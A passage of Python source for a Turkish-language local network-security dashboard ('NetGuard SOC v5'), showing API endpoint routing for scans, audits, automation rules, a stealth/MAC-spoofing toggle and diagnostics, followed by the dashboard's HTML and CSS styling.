                    res = json.dumps({"ok": True, "msg": "Zafiyet/yama kaydı eklendi", "record": rec}, ensure_ascii=False).encode("utf-8")
                    self._send(200, res, "application/json; charset=utf-8")
                elif action == "status":
                    ok, msg = update_vuln_status(payload.get("id", ""), payload.get("status", "Yamalandı"))
                    res = json.dumps({"ok": ok, "msg": msg}, ensure_ascii=False).encode("utf-8")
                    self._send(200 if ok else 400, res, "application/json; charset=utf-8")
                elif action == "delete":
                    ok, msg = delete_vuln_record(payload.get("id", ""))
                    res = json.dumps({"ok": ok, "msg": msg}, ensure_ascii=False).encode("utf-8")
                    self._send(200 if ok else 400, res, "application/json; charset=utf-8")
                else:
                    self._send(400, b'{"ok":false,"msg":"Gecersiz islem"}', "application/json")
            elif path == "/api/term_exec":
                ok, msg, out = exec_safe_diag_command(payload.get("command", ""))
                res = json.dumps({"ok": ok, "msg": msg, "output": out}, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 400, res, "application/json; charset=utf-8")
            elif path == "/api/term_cancel":
                ok, msg = cancel_diag_command()
                res = json.dumps({"ok": ok, "msg": msg}, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 400, res, "application/json; charset=utf-8")
            elif path == "/api/session_audit/scan":
                t_ips = payload.get("target_ips") if isinstance(payload, dict) else None
                ok, msg = run_full_session_audit(target_ips=t_ips)
                res = json.dumps({"ok": ok, "msg": msg, "state": FULL_AUDIT_STATE}, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 409, res, "application/json; charset=utf-8")
            elif path == "/api/session_audit/stop":
                ok, msg = stop_full_session_audit()
                res = json.dumps({"ok": ok, "msg": msg, "state": FULL_AUDIT_STATE}, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 400, res, "application/json; charset=utf-8")
            elif path == "/api/automation":
                act = payload.get("action", "add")
                if act == "add":
                    rec = add_automation_rule(
                        payload.get("target", "*"),
                        payload.get("trigger", "join"),
                        payload.get("action_type", "alert"),
                        payload.get("action_target", ""),
                        payload.get("label", ""),
                    )
                    res = json.dumps({"ok": True, "msg": "Otomasyon kuralı eklendi", "rule": rec}, ensure_ascii=False).encode("utf-8")
                    self._send(200, res, "application/json; charset=utf-8")
                elif act == "toggle":
                    ok, msg = toggle_automation_rule(payload.get("id", ""))
                    res = json.dumps({"ok": ok, "msg": msg}, ensure_ascii=False).encode("utf-8")
                    self._send(200 if ok else 400, res, "application/json; charset=utf-8")
                elif act == "delete":
                    ok, msg = delete_automation_rule(payload.get("id", ""))
                    res = json.dumps({"ok": ok, "msg": msg}, ensure_ascii=False).encode("utf-8")
                    self._send(200 if ok else 400, res, "application/json; charset=utf-8")
                else:
                    self._send(400, b'{"ok":false,"msg":"Gecersiz islem"}', "application/json")
            elif path == "/api/stealth":
                enable_flag = bool(payload.get("enable", False))
                spoof_flag = bool(payload.get("spoof_mac", False))
                rot_flag = bool(payload.get("ip_rotate", False))
                rot_int = int(payload.get("ip_rotate_interval", 45) or 45)
                ok, msg = set_stealth_mode(enable_flag, spoof_mac=spoof_flag)
                if ok and enable_flag and rot_flag:
                    set_ip_rotation_loop(True, interval_sec=rot_int)
                elif not enable_flag or not rot_flag:
                    set_ip_rotation_loop(False, interval_sec=rot_int)
                res = json.dumps({"ok": ok, "msg": msg, "stealth": STEALTH_STATE}, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 400, res, "application/json; charset=utf-8")
            elif path == "/api/speedtest":
                ok, msg = run_on_demand_speedtest()
                res = json.dumps({"ok": ok, "msg": msg, "speedtest": SPEEDTEST_STATE}, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 409, res, "application/json; charset=utf-8")
            elif path == "/api/safe_browse":
                ok, msg, info = inspect_safe_url(payload.get("url", ""), via_tor=bool(payload.get("via_tor", False)))
                res = json.dumps({"ok": ok, "msg": msg, "info": info}, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 400, res, "application/json; charset=utf-8")
            elif path == "/api/target_ping":
                ok, msg, info = probe_target_ping_advanced(
                    payload.get("target", ""),
                    count=payload.get("count", 4),
                    timeout_ms=payload.get("timeout_ms", 900),
                    tcp_port=payload.get("tcp_port", 0),
                )
                res = json.dumps({"ok": ok, "msg": msg, "result": info}, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 400, res, "application/json; charset=utf-8")
            elif path == "/api/emergency_restore":
                insp_ref = CTX.get("inspector")
                if insp_ref:
                    insp_ref.release_all()
                set_ip_rotation_loop(False)
                st_ok, st_msg = set_stealth_mode(False, spoof_mac=False)
                record_security_action("panel", "ACIL_GUVENLIK_SIFIRLAMA", "Tüm Ağ & Gizlilik", "OK", st_msg)
                res = json.dumps({"ok": True, "msg": f"Acil sıfırlama tamamlandı. {st_msg}"}, ensure_ascii=False).encode("utf-8")
                self._send(200, res, "application/json; charset=utf-8")
            elif path == "/api/scan_now":
                sc = CTX.get("scanner")
                if not sc:
                    res = json.dumps({"ok": False, "msg": "Tarayıcı henüz hazır değil"}, ensure_ascii=False).encode("utf-8")
                    self._send(400, res, "application/json; charset=utf-8")
                elif sc.scanning:
                    res = json.dumps({"ok": True, "running": True, "msg": "Tarama zaten devam ediyor..."}, ensure_ascii=False).encode("utf-8")
                    self._send(200, res, "application/json; charset=utf-8")
                else:
                    add_event("bilgi", "Manuel ağ taraması başlatıldı...")
                    threading.Thread(target=sc.scan, daemon=True).start()
                    res = json.dumps({"ok": True, "running": True, "msg": "Ağ taraması başlatıldı"}, ensure_ascii=False).encode("utf-8")
                    self._send(200, res, "application/json; charset=utf-8")
            else:
                self._send(404, b"Not found", "text/plain")
        except Exception as e:
            res = json.dumps({"ok": False, "msg": str(e)}, ensure_ascii=False).encode("utf-8")
            self._send(500, res, "application/json; charset=utf-8")


def start_web(host, port):
    if not _is_loopback_host(host):
        raise ValueError("Güvenlik nedeniyle web paneli yalnızca localhost/loopback adresinde dinleyebilir.")
    if not is_loopback_bind(host):
        raise ValueError("Unsafe bind address: DEDEKTIF X currently requires local-only web access")
    server = ThreadingHTTPServer((host, port), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


# ---------------------------------------------------------------- GELİŞMİŞ UI / UX DASHBOARD v5
DASHBOARD_HTML = r"""<!DOCTYPE html>
<html lang="tr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>NetGuard SOC v5 — Sahte Wi-Fi, Derin Cihaz Analizi & Ağ Kontrol Merkezi</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&family=JetBrains+Mono:wght@400;500;600&display=swap" rel="stylesheet">
<style>
:root{
  --bg:#06080f; --sidebar:#090d16; --panel:#0d1321; --panel-2:#121a2d;
  --surface-hover:#162038;
  --border:rgba(148,163,184,0.11); --border-hi:rgba(148,163,184,0.24);
  --text:#f1f5f9; --muted:#94a3b8; --dim:#64748b;
  --cyan:#38bdf8; --indigo:#818cf8; --violet:#c084fc; --green:#34d399; --red:#fb7185; --amber:#fbbf24;
  --shadow:0 10px 30px -12px rgba(0,0,0,0.65);
  --shadow-sm:0 2px 8px -2px rgba(0,0,0,0.45);
  --radius:14px; --radius-sm:9px;
}
*{box-sizing:border-box;scrollbar-width:thin;scrollbar-color:#26344f transparent}
body{
  margin:0;background:var(--bg);
  background-image:radial-gradient(ellipse 80% 50% at 50% -20%, rgba(56,189,248,0.07), transparent);
  color:var(--text);
  font-family:'Inter',-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;
  display:flex;min-height:100vh;overflow-x:hidden;line-height:1.5;
  -webkit-font-smoothing:antialiased;text-rendering:optimizeLegibility;
}
h1,h2,h3{letter-spacing:-0.025em}
svg.ico{width:15px;height:15px;stroke:currentColor;fill:none;stroke-width:1.85;stroke-linecap:round;stroke-linejoin:round;flex-shrink:0;vertical-align:middle}
svg.ico-sm{width:13px;height:13px}
svg.ico-lg{width:18px;height:18px}

/* --- SIDEBAR --- */
.sidebar{
  width:264px;background:var(--sidebar);border-right:1px solid var(--border);
  display:flex;flex-direction:column;padding:18px 14px 16px;
  position:fixed;top:0;bottom:0;left:0;z-index:20;
}
.brand{display:flex;align-items:center;gap:11px;padding:4px 6px 16px;border-bottom:1px solid var(--border)}
.brand-icon{
  width:38px;height:38px;border-radius:10px;flex-shrink:0;
  background:linear-gradient(135deg,#0ea5e9,#6366f1);
  display:grid;place-items:center;font-weight:800;font-size:14.5px;color:#fff;
  box-shadow:0 0 22px rgba(56,189,248,0.28), inset 0 1px 0 rgba(255,255,255,0.25);
}
.brand-info{min-width:0;flex:1}
.brand-head{display:flex;align-items:center;gap:6px}
.brand-title{font-weight:700;font-size:15px;letter-spacing:-0.02em;white-space:nowrap}
.brand-ver{
  font-size:9.5px;font-weight:700;color:var(--cyan);
  background:rgba(56,189,248,0.12);border:1px solid rgba(56,189,248,0.28);
  padding:1px 5.5px;border-radius:5px;line-height:1.3;
}
.brand-sub{font-size:10px;color:var(--muted);letter-spacing:0.06em;text-transform:uppercase;margin-top:2px;font-weight:600;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}

.nav-section-lbl{
  font-size:10px;font-weight:600;letter-spacing:0.08em;text-transform:uppercase;
  color:var(--dim);padding:14px 10px 6px;user-select:none;
}
.nav{display:flex;flex-direction:column;gap:3px;flex:1;overflow-y:auto}
.nav-item{
  position:relative;display:flex;align-items:center;justify-content:space-between;gap:8px;
  padding:9.5px 11px;border-radius:10px;color:var(--muted);cursor:pointer;
  font-size:13px;font-weight:500;transition:all .16s ease;border:1px solid transparent;
  min-height:40px;
}
.nav-text{display:inline-flex;align-items:center;gap:10px;min-width:0;flex:1}
.nav-label{white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.nav-item:hover{background:rgba(255,255,255,0.035);color:var(--text)}
.nav-item.active{
  background:rgba(56,189,248,0.10);color:var(--cyan);
  border-color:rgba(56,189,248,0.24);font-weight:600;
}
.nav-item.active::before{
  content:"";position:absolute;left:-14px;top:22%;bottom:22%;width:3px;
  border-radius:0 4px 4px 0;background:var(--cyan);box-shadow:0 0 10px var(--cyan);
}
.nav-badge{
  background:rgba(148,163,184,0.12);color:var(--muted);font-size:10px;
  padding:2.5px 7px;border-radius:99px;font-weight:600;font-variant-numeric:tabular-nums;
  white-space:nowrap;flex-shrink:0;line-height:1.25;letter-spacing:0.02em;
}
.nav-badge.live{background:rgba(52,211,153,0.16);color:var(--green);border:1px solid rgba(52,211,153,0.3)}
.nav-badge.off{background:rgba(100,116,139,0.12);color:var(--dim)}
.nav-item.active .nav-badge{background:rgba(56,189,248,0.22);color:var(--cyan);border:1px solid rgba(56,189,248,0.4)}

.sys-box{
  background:rgba(13,19,33,0.8);border:1px solid var(--border);
  border-radius:12px;padding:11px 13px;font-size:11px;color:var(--muted);line-height:1.6;
  margin-top:12px;
}
.sys-head{
  display:flex;align-items:center;justify-content:space-between;
  font-size:10px;font-weight:700;letter-spacing:0.08em;text-transform:uppercase;
  color:var(--dim);padding-bottom:7px;margin-bottom:5px;border-bottom:1px solid rgba(255,255,255,0.05);
}
.sys-row{display:flex;justify-content:space-between;align-items:center;gap:8px;padding:3px 0}
.sys-row+.sys-row{border-top:1px solid rgba(255,255,255,0.035)}
.sys-val{color:var(--text);font-family:'JetBrains Mono',Consolas,monospace;font-size:10.5px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis;max-width:148px}
.sys-val.ok{color:var(--green)}
.sys-val.ok::before{content:"";display:inline-block;width:6px;height:6px;border-radius:50%;background:var(--green);margin-right:5px;box-shadow:0 0 6px var(--green);vertical-align:middle}
.sys-val.warn{color:var(--amber)}

/* --- MAIN & TOPBAR --- */
.main{margin-left:264px;flex:1;padding:24px 30px;max-width:calc(100vw - 264px)}
.topbar{
  display:flex;justify-content:space-between;align-items:center;gap:16px;flex-wrap:wrap;
  margin:-24px -30px 22px;padding:16px 30px;position:sticky;top:0;z-index:15;
  background:rgba(6,8,15,0.82);backdrop-filter:blur(14px);-webkit-backdrop-filter:blur(14px);
  border-bottom:1px solid var(--border);
}
.page-title{font-size:19.5px;font-weight:700;margin:0}
.page-sub{color:var(--muted);font-size:12px;margin-top:3px}
.top-actions{display:flex;align-items:center;gap:8px;flex-wrap:wrap}
.status-pill{
  display:inline-flex;align-items:center;gap:8px;
  background:rgba(13,19,33,0.9);border:1px solid var(--border);
  padding:7px 14px;border-radius:99px;font-size:11.5px;font-weight:600;letter-spacing:0.02em;
}
.dot{width:8px;height:8px;border-radius:50%;background:var(--green);box-shadow:0 0 10px var(--green);animation:pulseDot 2.2s infinite}
.dot.off{background:var(--amber);box-shadow:0 0 10px var(--amber);animation:none}
@keyframes pulseDot{0%,100%{opacity:1;transform:scale(1)}50%{opacity:.55;transform:scale(0.88)}}

/* --- KPI CARDS --- */
.kpi-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(190px,1fr));gap:14px;margin-bottom:20px}
.kpi{
  background:linear-gradient(180deg, rgba(18,26,45,0.65) 0%, var(--panel) 100%);
  border:1px solid var(--border);border-radius:var(--radius);padding:16px 18px;
  position:relative;overflow:hidden;box-shadow:var(--shadow-sm);
  transition:transform .16s ease,border-color .16s ease,box-shadow .16s ease;
}
.kpi::after{content:"";position:absolute;top:0;left:0;right:0;height:1.5px;background:linear-gradient(90deg,transparent,rgba(56,189,248,0.45),transparent)}
.kpi:hover{border-color:var(--border-hi);transform:translateY(-2px);box-shadow:var(--shadow)}
.kpi-lbl{color:var(--muted);font-size:11.5px;font-weight:500;display:flex;justify-content:space-between;align-items:center}
.kpi-val{font-size:22.5px;font-weight:700;margin:8px 0 4px;letter-spacing:-0.03em;font-variant-numeric:tabular-nums}
.kpi-sub{font-size:11.5px;color:var(--dim);font-weight:500;font-variant-numeric:tabular-nums}

.c-green{color:var(--green)} .c-cyan{color:var(--cyan)} .c-amber{color:var(--amber)} .c-red{color:var(--red)} .c-indigo{color:var(--indigo)} .c-violet{color:var(--violet)} .c-dim{color:var(--dim)}

/* --- PANELS --- */
.grid-2{display:grid;grid-template-columns:repeat(auto-fit,minmax(440px,1fr));gap:18px;margin-bottom:20px}
.grid-focus{display:grid;grid-template-columns:1.2fr 1fr;gap:18px;margin-bottom:20px}
.panel{
  background:var(--panel);border:1px solid var(--border);border-radius:var(--radius);
  padding:20px;box-shadow:var(--shadow);transition:border-color .16s ease;
}
.panel:hover{border-color:var(--border-hi)}
.panel-head{display:flex;justify-content:space-between;align-items:center;margin-bottom:14px;flex-wrap:wrap;gap:10px}
.panel-title{font-size:14.5px;font-weight:600;margin:0;display:inline-flex;align-items:center;gap:8px;color:var(--text)}
.panel-title svg.ico{color:var(--cyan)}
.panel-hint{font-size:11.5px;color:var(--muted);margin-top:2px}
canvas{width:100%;height:205px;display:block;border-radius:8px}
.panel .feed::-webkit-scrollbar, .table-wrap::-webkit-scrollbar{height:6px;width:6px}
.panel .feed::-webkit-scrollbar-thumb, .table-wrap::-webkit-scrollbar-thumb{background:#283755;border-radius:99px}

.bar-list{display:flex;flex-direction:column;gap:9px}
.bar-row{background:#090e1a;border:1px solid var(--border);border-radius:10px;padding:10px 13px;transition:border-color .15s}
.bar-row:hover{border-color:var(--border-hi)}
.bar-top{display:flex;justify-content:space-between;font-size:12px;margin-bottom:6px;font-variant-numeric:tabular-nums}
.bar-track{height:6px;background:rgba(148,163,184,0.12);border-radius:99px;overflow:hidden}
.bar-fill{height:100%;background:linear-gradient(90deg,var(--cyan),var(--indigo));border-radius:99px;transition:width .35s ease}

.density-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(220px,1fr));gap:14px}
.density-item{background:#090e1a;border:1px solid var(--border);border-radius:11px;padding:14px 16px}
.density-lbl{font-size:12px;color:var(--muted);display:flex;justify-content:space-between;align-items:center;margin-bottom:8px;gap:6px}
.density-sub{font-size:11px;color:var(--dim);margin-top:6px;font-variant-numeric:tabular-nums}
.density-big{font-size:25px;font-weight:700;font-variant-numeric:tabular-nums}
.density-item .bar-track{height:7px}

/* --- INPUTS & FILTERS --- */
.toolbar{display:flex;gap:8px;margin-bottom:16px;flex-wrap:wrap;align-items:center;position:relative}
.search-input, select.dev-select{
  flex:1;min-width:210px;background:#080c17;border:1px solid var(--border);
  color:var(--text);padding:9px 13px 9px 36px;border-radius:var(--radius-sm);
  font-size:12.5px;outline:none;transition:border-color .15s,box-shadow .15s;
  background-image:url("data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg' width='14' height='14' viewBox='0 0 24 24' fill='none' stroke='%2364748b' stroke-width='2' stroke-linecap='round' stroke-linejoin='round'><circle cx='11' cy='11' r='8'/><line x1='21' y1='21' x2='16.65' y2='16.65'/></svg>");
  background-repeat:no-repeat;background-position:12px center;
}
select.dev-select{padding-left:13px;background-image:none;cursor:pointer}
.search-input:focus, select.dev-select:focus{border-color:rgba(56,189,248,0.65);box-shadow:0 0 0 3px rgba(56,189,248,0.12)}
.filter-btn{
  background:#0a101f;border:1px solid var(--border);color:var(--muted);
  padding:8px 13px;border-radius:var(--radius-sm);font-size:12px;cursor:pointer;
  font-weight:500;transition:all .15s ease;display:inline-flex;align-items:center;gap:6px;
}
.filter-btn:hover{color:var(--text);border-color:var(--border-hi);background:#10192e}
.filter-btn.active{
  background:rgba(56,189,248,0.12);color:var(--cyan);
  border-color:rgba(56,189,248,0.45);font-weight:600;
  box-shadow:inset 0 1px 0 rgba(56,189,248,0.15);
}
.dev-count-hint{font-size:11.5px;color:var(--dim);margin-left:auto;font-variant-numeric:tabular-nums}
.tag-custom-type{font-size:9.5px;color:var(--violet);font-weight:600}

.toggle-lbl{
  display:inline-flex;align-items:center;gap:7px;font-size:12px;color:var(--muted);
  background:#080c17;border:1px solid var(--border);padding:7.5px 12px;
  border-radius:var(--radius-sm);cursor:pointer;user-select:none;transition:border-color .15s;
}
.toggle-lbl:hover{border-color:var(--border-hi);color:var(--text)}
.toggle-lbl input{accent-color:var(--cyan);cursor:pointer}

/* --- TABLE --- */
.table-wrap{overflow-x:auto;border-radius:10px;border:1px solid var(--border)}
table{width:100%;border-collapse:collapse;min-width:1180px}
thead th{
  text-align:left;font-size:10.5px;color:var(--muted);font-weight:600;letter-spacing:0.06em;
  padding:11px 12px;border-bottom:1px solid var(--border);text-transform:uppercase;
  background:#090e1a;position:sticky;top:0;z-index:2;
}
td{padding:11px 12px;font-size:12.5px;border-bottom:1px solid rgba(148,163,184,0.07);vertical-align:middle;font-variant-numeric:tabular-nums}
tbody tr{transition:background .12s ease}
tbody tr:nth-child(even){background:rgba(255,255,255,0.01)}
tbody tr:hover{background:rgba(56,189,248,0.055)}
tbody tr.row-blocked{background:rgba(251,113,133,0.06)}
tbody tr.row-watch{background:rgba(129,140,248,0.07)}

.mono{font-family:'JetBrains Mono',Consolas,monospace;font-size:11.8px;font-variant-numeric:tabular-nums}
.tag{display:inline-flex;align-items:center;gap:5px;padding:3.5px 9px;border-radius:99px;font-size:11px;font-weight:600}
.tag::before{content:"";width:6px;height:6px;border-radius:50%;background:currentColor;flex:none}
.tag-on{background:rgba(52,211,153,0.11);color:var(--green);border:1px solid rgba(52,211,153,0.26)}
.tag-off{background:rgba(100,116,139,0.14);color:var(--muted);border:1px solid rgba(100,116,139,0.18)}
.tag-off::before{box-shadow:none}
.tag-blk{background:rgba(251,113,133,0.13);color:var(--red);border:1px solid rgba(251,113,133,0.3)}
.tag-watch{background:rgba(129,140,248,0.15);color:var(--indigo);border:1px solid rgba(129,140,248,0.34)}
.tag-rogue{background:rgba(251,191,36,0.14);color:var(--amber);border:1px solid rgba(251,191,36,0.32)}
.tag-on::before,.tag-blk::before,.tag-watch::before,.tag-rogue::before{box-shadow:0 0 6px currentColor}

.port-badge{
  display:inline-block;background:rgba(56,189,248,0.09);color:var(--cyan);
  padding:2px 7px;border-radius:5px;font-size:10.5px;margin:1px 2px;
  font-family:'JetBrains Mono',Consolas,monospace;border:1px solid rgba(56,189,248,0.2);
}
.edit-icon{
  display:inline-flex;align-items:center;justify-content:center;
  width:20px;height:20px;border-radius:5px;cursor:pointer;color:var(--dim);
  margin-left:4px;vertical-align:middle;transition:all .14s ease;
}
.edit-icon:hover{color:var(--cyan);background:rgba(56,189,248,0.12)}

/* --- BUTTON SYSTEM --- */
.btn-group{display:flex;gap:6px;flex-wrap:wrap;align-items:center}
.btn{
  padding:7px 12px;border-radius:8px;font-size:11.8px;font-weight:600;cursor:pointer;
  border:1px solid transparent;transition:all .15s ease;white-space:nowrap;
  text-decoration:none;display:inline-flex;align-items:center;gap:6px;
  box-shadow:inset 0 1px 0 rgba(255,255,255,0.05);
}
.btn:active:not(:disabled){transform:scale(0.97)}
.btn-watch{background:rgba(129,140,248,0.14);color:var(--indigo);border-color:rgba(129,140,248,0.32)}
.btn-watch:hover:not(:disabled){background:rgba(129,140,248,0.24);border-color:rgba(129,140,248,0.55)}
.btn-watch.active{background:var(--indigo);color:#06080f;border-color:var(--indigo)}
.btn-block{background:rgba(251,113,133,0.14);color:var(--red);border-color:rgba(251,113,133,0.32)}
.btn-block:hover:not(:disabled){background:rgba(251,113,133,0.24);border-color:rgba(251,113,133,0.55)}
.btn-block.active{background:var(--red);color:#06080f;border-color:var(--red)}
.btn-amber{background:rgba(251,191,36,0.14);color:var(--amber);border-color:rgba(251,191,36,0.32)}
.btn-amber:hover:not(:disabled){background:rgba(251,191,36,0.24);border-color:rgba(251,191,36,0.55)}
.btn-amber.active{background:var(--amber);color:#06080f;border-color:var(--amber)}
.btn-norm{background:rgba(52,211,153,0.14);color:var(--green);border-color:rgba(52,211,153,0.32)}
.btn-norm:hover:not(:disabled){background:rgba(52,211,153,0.24);border-color:rgba(52,211,153,0.55)}
.btn-ghost{background:#101729;color:var(--text);border-color:var(--border-hi)}
.btn-ghost:hover:not(:disabled){border-color:rgba(56,189,248,0.55);color:var(--cyan);background:#142038}
.btn:disabled{opacity:0.35;cursor:not-allowed}
.btn:focus-visible, .filter-btn:focus-visible, .nav-item:focus-visible,
.search-input:focus-visible, select.dev-select:focus-visible{
  outline:2px solid var(--cyan);outline-offset:2px;
}

/* --- FEEDS & CARDS --- */
.feed{max-height:480px;overflow-y:auto;display:flex;flex-direction:column;gap:7px}
.site-card{
  display:flex;align-items:center;justify-content:space-between;gap:12px;
  padding:10px 13px;background:#080c17;border:1px solid var(--border);
  border-radius:10px;font-size:12.5px;transition:border-color .14s;
}
.site-card:hover{border-color:var(--border-hi)}
.site-left{display:flex;align-items:center;gap:10px;flex-wrap:wrap}
.site-brand{font-weight:600;font-size:13px;color:var(--text)}
.site-root{font-family:'JetBrains Mono',Consolas,monospace;font-size:11.5px;color:var(--green);background:rgba(52,211,153,0.1);border:1px solid rgba(52,211,153,0.2);padding:2px 8px;border-radius:6px}
.site-dev{font-size:11.5px;color:var(--cyan);background:rgba(56,189,248,0.1);padding:2.5px 9px;border-radius:99px;font-weight:500;display:inline-flex;align-items:center;gap:5px}
.site-raw{font-size:11px;color:var(--dim);font-family:'JetBrains Mono',Consolas,monospace}

.feed-item{display:flex;align-items:center;gap:12px;padding:9px 12px;background:#080c17;border:1px solid var(--border);border-radius:9px;font-size:12px;transition:border-color .14s,background .14s}
.feed-item:hover{border-color:var(--border-hi);background:#0b1121}
.feed-time{color:var(--dim);font-family:'JetBrains Mono',Consolas,monospace;font-size:11px;white-space:nowrap}
.feed-ip{color:var(--cyan);font-family:'JetBrains Mono',Consolas,monospace;min-width:112px;font-weight:600}
.feed-proto{font-size:10px;padding:2px 7px;border-radius:5px;background:rgba(251,191,36,0.14);color:var(--amber);font-weight:700;white-space:nowrap}
.feed-proto.blk{background:rgba(251,113,133,0.18);color:var(--red)}

.step-item{display:flex;gap:12px;padding:10px 12px;background:#080c17;border-left:3px solid var(--cyan);border-radius:0 9px 9px 0;font-size:12px;align-items:flex-start}
.step-item.APP{border-left-color:var(--green)}
.step-item.BLOCK{border-left-color:var(--red)}
.step-item.MODE{border-left-color:var(--amber)}
.step-item.CONN{border-left-color:var(--indigo)}

.focus-banner{
  background:linear-gradient(135deg,rgba(129,140,248,0.14),rgba(56,189,248,0.06));
  border:1px solid rgba(129,140,248,0.28);border-radius:var(--radius);
  padding:18px 22px;margin-bottom:20px;display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:16px;
}
.ap-banner{
  background:linear-gradient(135deg,rgba(251,191,36,0.12),rgba(56,189,248,0.06));
  border:1px solid rgba(251,191,36,0.3);border-radius:var(--radius);padding:20px;margin-bottom:20px;
}

.section{display:none}
.section.active{display:block;animation:fadeIn .18s ease}
@keyframes fadeIn{from{opacity:0;transform:translateY(4px)}to{opacity:1;transform:translateY(0)}}

.empty-state{text-align:center;padding:36px 20px;color:var(--muted);font-size:13px}
.empty-state .es-icon{
  width:44px;height:44px;border-radius:12px;background:rgba(56,189,248,0.08);
  border:1px solid rgba(56,189,248,0.18);color:var(--cyan);
  display:grid;place-items:center;margin:0 auto 12px;
}

/* --- TOAST NOTIFICATIONS --- */
.toast-stack{position:fixed;bottom:20px;right:20px;z-index:999;display:flex;flex-direction:column;gap:8px;pointer-events:none}
.toast{
  pointer-events:auto;min-width:250px;max-width:380px;padding:11px 14px;border-radius:10px;
  background:rgba(13,19,33,0.96);border:1px solid var(--border-hi);color:var(--text);
  font-size:12.5px;box-shadow:0 12px 30px rgba(0,0,0,0.6);backdrop-filter:blur(10px);
  display:flex;align-items:center;gap:9px;animation:toastIn .2s ease;
}
.toast.ok{border-color:rgba(52,211,153,0.45)}
.toast.err{border-color:rgba(251,113,133,0.45)}
.toast.info{border-color:rgba(56,189,248,0.45)}
@keyframes toastIn{from{opacity:0;transform:translateY(10px)}to{opacity:1;transform:translateY(0)}}

@media(max-width:1050px){.grid-focus{grid-template-columns:1fr}}
@media(max-width:1150px){.grid-2{grid-template-columns:repeat(auto-fit,minmax(340px,1fr))}}
@media(max-width:900px){
  .sidebar{width:68px;padding:16px 8px}
  .brand-info,.nav-section-lbl,.nav-label,.nav-badge,.sys-box{display:none}
  .nav-item{justify-content:center;padding:11px}
  .main{margin-left:68px;max-width:calc(100vw - 68px);padding:18px}
}

/* --- GELİŞMİŞ CANLI AĞ HARİTASI v2 (500+ CİHAZ ÖLÇEKLENEBİLİR SOC) --- */
.topo-controls{display:flex;gap:8px;flex-wrap:wrap;align-items:center;margin-bottom:12px}
.topo-controls .search-input{min-width:210px;max-width:300px;padding:7.5px 12px 7.5px 34px;font-size:12px}
.topo-breadcrumb{display:flex;align-items:center;gap:6px;flex-wrap:wrap;margin-bottom:10px;font-size:12px;color:var(--muted)}
.topo-crumb{background:#0a101f;border:1px solid var(--border);color:var(--text);padding:4.5px 10px;border-radius:8px;cursor:pointer;font-weight:600;font-size:11.5px;transition:all .15s;display:inline-flex;align-items:center;gap:5px}
.topo-crumb:hover{border-color:rgba(56,189,248,0.5);color:var(--cyan)}
.topo-crumb.active{background:rgba(56,189,248,0.12);border-color:rgba(56,189,248,0.4);color:var(--cyan);cursor:default}
.topo-pager{margin-left:auto;display:flex;align-items:center;gap:6px;font-size:11.5px;color:var(--muted)}
.topo-pager button{background:#0a101f;border:1px solid var(--border);color:var(--text);padding:4px 9px;border-radius:7px;cursor:pointer;font-size:11.5px;font-weight:600}
.topo-pager button:hover:not(:disabled){border-color:var(--cyan);color:var(--cyan)}
.topo-pager button:disabled{opacity:0.35;cursor:not-allowed}
.topo-shell{display:grid;grid-template-columns:1fr 330px;gap:14px;align-items:stretch}
.topo-stage{position:relative;background:radial-gradient(circle at 50% 50%, #0d1629 0%, #050810 100%);border:1px solid var(--border);border-radius:12px;overflow:hidden;min-height:590px}
.topo-stage canvas{width:100%;height:590px;display:block;cursor:grab}
.topo-stage canvas.grabbing{cursor:grabbing}
.topo-zoom-bar{position:absolute;bottom:14px;right:14px;display:flex;gap:5px;background:rgba(9,13,22,0.92);border:1px solid var(--border);padding:5px;border-radius:10px;backdrop-filter:blur(8px);z-index:4}
.topo-zoom-bar button{background:#101729;border:1px solid var(--border-hi);color:var(--text);width:30px;height:28px;border-radius:7px;cursor:pointer;font-weight:700;font-size:13px;transition:border-color .15s,color .15s}
.topo-zoom-bar button:hover{border-color:var(--cyan);color:var(--cyan)}
.topo-legend{position:absolute;top:12px;left:12px;display:flex;gap:10px;flex-wrap:wrap;background:rgba(9,13,22,0.86);border:1px solid var(--border);padding:6px 11px;border-radius:9px;font-size:11px;color:var(--muted);pointer-events:none;backdrop-filter:blur(6px);z-index:4}
.topo-tooltip{position:absolute;pointer-events:none;background:rgba(9,13,22,0.97);border:1px solid var(--border-hi);border-radius:9px;padding:8px 11px;font-size:11.5px;color:var(--text);box-shadow:0 8px 24px rgba(0,0,0,0.68);display:none;z-index:6;max-width:255px}
.topo-inspector{background:#090d16;border:1px solid var(--border);border-radius:12px;padding:16px;display:flex;flex-direction:column;gap:12px;max-height:590px;overflow-y:auto}
.topo-kv{display:flex;justify-content:space-between;gap:8px;font-size:12px;padding:6px 0;border-bottom:1px solid rgba(255,255,255,0.04)}
.topo-kv span:first-child{color:var(--muted);flex-shrink:0}
.topo-kv span:last-child{text-align:right;word-break:break-word}
.topo-actions-grid{display:grid;grid-template-columns:1fr 1fr;gap:7px;margin-top:4px}
.topo-actions-grid .btn{justify-content:center;width:100%}

/* --- 500+ CİHAZ YOĞUNLUK MATRİSİ (HEATMAP GRID) --- */
.topo-matrix{display:none;height:590px;overflow-y:auto;padding:52px 16px 16px;flex-direction:column;gap:14px}
.topo-matrix.active{display:flex}
.tm-group{background:rgba(13,19,33,0.75);border:1px solid var(--border);border-radius:11px;padding:12px}
